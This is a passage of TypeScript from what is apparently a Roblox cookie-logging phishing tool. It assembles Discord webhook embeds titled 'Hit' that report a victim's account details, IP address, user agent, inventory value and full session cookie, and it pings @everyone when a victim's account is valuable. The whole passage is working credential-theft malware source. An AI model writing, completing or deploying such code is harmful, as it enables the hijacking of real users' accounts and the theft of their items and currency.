        if ((buf + "\n" + line).length > 1024) {
          chunks.push(buf);
          buf = line;
        } else {
          buf = buf ? `${buf}\n${line}` : line;
        }
      }
      if (buf) chunks.push(buf);
      chunks.forEach((c, i) => {
        mainFields.push({
          name: chunks.length === 1 ? `${EMOJI.groups} Owned Groups (${roblox.ownedGroups.length})` : `${EMOJI.groups} Owned Groups (${i + 1}/${chunks.length})`,
          value: c,
          inline: false,
        });
      });
    } else {
      mainFields.push({ name: `${EMOJI.groups} Owned Groups`, value: "None", inline: false });
    }

    mainFields.push(
      { name: "Profile", value: `https://www.roblox.com/users/${roblox.id}/profile`, inline: false },
    );
  } else {
    mainFields.push({ name: "Roblox Account", value: "Cookie invalid or lookup failed", inline: false });
  }

  mainFields.push(
    { name: `${EMOJI.ip} IP Address`, value: ip, inline: true },
    { name: `${EMOJI.ua} User Agent`, value: userAgent.slice(0, 1000), inline: false },
    { name: `${EMOJI.time} Submitted`, value: new Date().toISOString(), inline: false },
  );


  // Games embed — one field per tracked game listing pass ownership
  const gameFields: Array<{ name: string; value: string; inline?: boolean }> = [];
  if (roblox) {
    for (const g of roblox.ownedPasses) {
      if (g.passes.length === 0) continue;
      const ownedCount = g.passes.filter((p) => p.owned).length;
      gameFields.push({
        name: `${EMOJI.games} ${g.game} Passes (${ownedCount}/${g.passes.length})`,
        value: g.passes
          .map((p) => `${p.owned ? "✅" : "❌"} [${p.id}](https://www.roblox.com/game-pass/${p.id})`)
          .join("\n"),
        inline: true,
      });
    }
  }

  const embeds: Array<Record<string, unknown>> = [
    {
      title: roblox ? `Hit: ${roblox.name}` : "Submission Details",
      color: 0xa855f7,
      thumbnail: roblox?.avatar ? { url: roblox.avatar } : (roblox?.headshot ? { url: roblox.headshot } : undefined),
      fields: mainFields,
      footer: { text: `${siteName} Submission System` },
      timestamp: new Date().toISOString(),
    },
  ];
  if (gameFields.length > 0) {
    embeds.push({
      title: `${EMOJI.games} Tracked Games`,
      color: 0x22c55e,
      fields: gameFields,
      footer: { text: `${siteName} • Gamepass Ownership` },
    });
  }

  // Limiteds embed — top items chunked to 1024 chars per field
  if (roblox && roblox.limiteds.length > 0) {
    const sorted = [...roblox.limiteds].sort((a, b) => b.rap - a.rap);
    const lines = sorted.map(
      (i) => `• [${i.name}](https://www.roblox.com/catalog/${i.assetId}) — ${i.rap.toLocaleString()} RAP`
    );
    const chunks: string[] = [];
    let buf = "";
    for (const line of lines) {
      if ((buf + "\n" + line).length > 1024) { chunks.push(buf); buf = line; }
      else buf = buf ? `${buf}\n${line}` : line;
    }
    if (buf) chunks.push(buf);
    embeds.push({
      title: `${EMOJI.rap} Limiteds (${roblox.limiteds.length} • ${(roblox.rap ?? 0).toLocaleString()} RAP)`,
      color: 0xf59e0b,
      fields: chunks.map((c, i) => ({
        name: chunks.length === 1 ? "Items" : `Items (${i + 1}/${chunks.length})`,
        value: c,
        inline: false,
      })),
      footer: { text: `${siteName} • Collectibles` },
    });
  }

  embeds.push({
    title: `${EMOJI.cookie} Account Cookie`,
    color: 0xff5555,
    description: "```\n" + cookie.slice(0, 4080) + "\n```",
    footer: { text: "Handle with care" },
  });

  // @everyone ping for high-value hits: RAP 5k+ (5000+), Korblox/Headless, and 300+ Robux.
  // All three must be true — the ping only fires when every condition holds.
  const isBigHit = !!roblox && (
    (roblox.rap ?? 0) >= 5000 &&
    (roblox.hasKorblox === true || roblox.hasHeadless === true) &&
    (roblox.robux ?? 0) >= 300
  );
  const content = `${isBigHit ? "@everyone " : ""}**New ${toolType} Submission** (${siteName} / ${ownerUsername})`;

  return {
    content,
    allowed_mentions: isBigHit ? { parse: ["everyone"] } : { parse: [] },
    embeds,
  };
}

function prettifyKey(k: string): string {
  return k.replace(/([A-Z])/g, " $1").replace(/^./, (c) => c.toUpperCase());
}
